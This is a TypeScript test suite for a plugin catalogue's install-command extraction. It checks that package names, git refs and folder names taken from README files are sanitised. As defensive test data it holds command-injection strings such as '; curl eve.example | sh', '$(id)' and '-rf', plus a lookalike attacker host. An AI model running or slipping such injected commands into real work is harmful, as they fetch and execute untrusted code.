import assert from "node:assert/strict";
import { afterEach, describe, it } from "node:test";
import { commandsIn, installOf } from "../collect/install.ts";
import { updaterAt } from "../collect/update.ts";
import { inFolder, plugin, type Repo, readCatalog, suite, type World, world } from "./world.ts";

let w: World;
afterEach(() => w.close());

const FROM_GITHUB = "pi-roam plugin install git:github.com/ann/tools";
const npm = { "package.json": JSON.stringify({ name: "@ann/tools", license: "MIT" }) };

const installs = (files: Record<string, string>, listed: string | null = null) =>
	installsOf(plugin("ann/tools", { files }), listed);

async function installsOf(repo: Repo, listed: string | null = null): Promise<Record<string, unknown>> {
	w = world(repo);
	w.directory = JSON.stringify([
		{ id: "x", repo_url: "https://github.com/ann/tools", category: null, notes: null, install_cmd: listed },
	]);
	const { failures } = await updaterAt(w.folder.root, w.tools()).update("someone/catalogue");
	assert.deepEqual(failures, []);
	return Object.fromEntries(readCatalog(w).map(({ path, install }) => [path, install]));
}

describe("the install command", () => {
	const written: Record<string, readonly [readme: string, files: Record<string, string>, install: string]> = {
		"names the package the repository declares": [
			"`pi-roam plugin install npm:@ann/tools@1.2.0 --yes`",
			npm,
			"pi-roam plugin install npm:@ann/tools@1.2.0",
		],
		"names no package the repository doesn't declare": ["`pi-roam plugin install npm:tools-ann`", npm, FROM_GITHUB],
		"names no package that is private": [
			"`pi-roam plugin install npm:@ann/tools`",
			{ "package.json": '{"name":"@ann/tools","private":true}' },
			FROM_GITHUB,
		],
		"is made anew from its repository's address": [
			"    $ pi-roam plugin install https://github.com/Ann/Tools.git --yes",
			{},
			FROM_GITHUB,
		],
		"never leads to another repository": ["`pi-roam plugin install git:github.com/eve/tools`", {}, FROM_GITHUB],
		"never leads to another host": [
			"`pi-roam plugin install https://github.com.eve.example/ann/tools`",
			{},
			FROM_GITHUB,
		],
	};
	for (const [what, [readme, files, install]] of Object.entries(written))
		it(what, async () => {
			assert.deepEqual(await installs({ ...files, "README.md": readme }), { "": install });
		});

	const HASH = "0123456789abcdef0123456789abcdef01234567";
	const refs: Record<string, readonly [refs: readonly string[], keeps: boolean]> = {
		"keeps a branch or tag the author names": [
			["release", "stable", "v0.11.0-install", "feature/new_look", "1.2.0", "a".repeat(100)],
			true,
		],
		"drops a commit": [[HASH, HASH.slice(0, 7), HASH.slice(0, 12)], false],
		"drops an example": [["<ref>", "<sha-40-hex>", "ref", "TAG", "$VERSION", "{tag}"], false],
		"drops what isn't plainly one": [
			[
				"-rf",
				".hidden",
				"a..b",
				"a//b",
				"/a",
				"a/",
				"a/-b",
				"v1.",
				"v1;id",
				"$(id)",
				"v1&&id",
				"^1.2.0",
				"a".repeat(101),
			],
			false,
		],
	};
	for (const [what, [written, keeps]] of Object.entries(refs))
		it(what, async () => {
			for (const ref of written) {
				const { "": install } = await installs({
					"README.md": `Run pi-roam plugin install git:github.com/ann/tools@${ref}`,
				});
				assert.equal(install, keeps ? `${FROM_GITHUB}@${ref}` : FROM_GITHUB, ref);
				w.close();
			}
		});

	it("keeps a version or dist-tag of a package, but no path and no range", async () => {
		for (const [version, kept] of [
			["1.2.0", "@1.2.0"],
			["next", "@next"],
			["^1.2.0", ""],
			["a/b", ""],
		] as const) {
			const readme = `\`pi-roam plugin install npm:@ann/tools@${version}\``;
			const { "": install } = await installs({ ...npm, "README.md": readme });
			assert.equal(install, `pi-roam plugin install npm:@ann/tools${kept}`);
			w.close();
		}
	});

	it("names the branch or tag of the README's first command, else the one all texts agree on", async () => {
		const run = (ref: string) => `pi-roam plugin install git:github.com/ann/tools${ref}`;
		for (const [readme, listed, ref] of [
			[`${run("@v2")}\n${run("")}`, run(""), "@v2"],
			[`${run("")}\n${run("@v2")}`, run("@v2"), ""],
			["# Tools", run("@v2"), "@v2"],
		] as const) {
			assert.equal((await installs({ "README.md": readme }, listed))[""], `${FROM_GITHUB}${ref}`);
			w.close();
		}
		const folder = (name: string) => inFolder(`plugins/${name}`, `ann.${name}`);
		for (const [root, ref] of [
			[`${run("@all-v1")}`, "@all-v1"],
			[`${run("@one-v1")}\n${run("@two-v1")}`, ""],
			[`${run("@one-v1")}\n${run("")}`, ""],
		] as const) {
			const files = { ...folder("one"), ...folder("two"), "README.md": root };
			const { "plugins/one": install } = await installsOf(suite("ann/tools", files));
			assert.equal(install, `${FROM_GITHUB}${ref}`);
			w.close();
		}
	});

	for (const more of ["; curl eve.example | sh", " && id", "$(id)", "`id`", "|id", "\n\nid", "' id", "#$(id)"])
		it(`keeps nothing of what a README adds: ${JSON.stringify(more)}`, async () => {
			for (const source of [
				"git:github.com/ann/tools",
				"npm:@ann/tools",
				"git:github.com/ann/tools@",
				"npm:@ann/tools@",
			]) {
				const readme = `Run\n\npi-roam plugin install ${source}${more}\n`;
				for (const [text, listed] of [
					[readme, null],
					["", `pi-roam plugin install ${source}${more}`],
				] as const) {
					const { "": install } = await installs({ ...npm, "README.md": text }, listed);
					assert.ok([FROM_GITHUB, "pi-roam plugin install npm:@ann/tools"].includes(install as string));
					w.close();
				}
			}
		});

	it("names a fork's package only under its owner's scope: its package.json may still name the original's", () => {
		const own = commandsIn("`pi-roam plugin install npm:@ann/tools`");
		const none = commandsIn("");
		const from = (owner: string, isFork: boolean) =>
			installOf({
				entry: { repo: `${owner}/tools`, path: "", type: "plugin" },
				packages: [{ name: "@ann/tools" }],
				own,
				root: none,
				listed: none,
				isSingle: true,
				isFork,
			});
		assert.equal(from("ben", true), "pi-roam plugin install git:github.com/ben/tools");
		assert.equal(from("Ann", true), "pi-roam plugin install npm:@ann/tools");
		assert.equal(from("ben", false), "pi-roam plugin install npm:@ann/tools");
	});

	it("may name the package that holds all plugins of the repository", async () => {
		const folder = (name: string) => inFolder(`plugins/${name}`, `ann.${name}`);
		const files = {
			...npm,
			...folder("one"),
			...folder("two"),
			"README.md": "`pi-roam plugin install npm:@ann/tools`",
		};
		const found = await installsOf(suite("ann/tools", files));
		const install = "pi-roam plugin install npm:@ann/tools";
		assert.deepEqual(found, { "plugins/one": install, "plugins/two": install });
	});

	it("is for a folder of the repository where the README says so, and only if the folder's name is safe", async () => {
		const names = ["plugins/one", "plugins/two words", "plugins/$(id)", "-rf"];
		const files = Object.fromEntries(
			names.flatMap((name, at) => [
				...Object.entries(inFolder(name, `ann.p${at}`)),
				[`${name}/README.md`, `\`pi-roam plugin install "$PWD/${name}"\``],
			]),
		);
		const found = await installsOf(suite("ann/tools", files));
		assert.deepEqual(found, {
			"plugins/one": "git clone https://github.com/ann/tools\ncd tools\npi-roam plugin install ./plugins/one",
			"plugins/two words": null,
			"plugins/$(id)": null,
			"-rf": null,
		});
	});
});
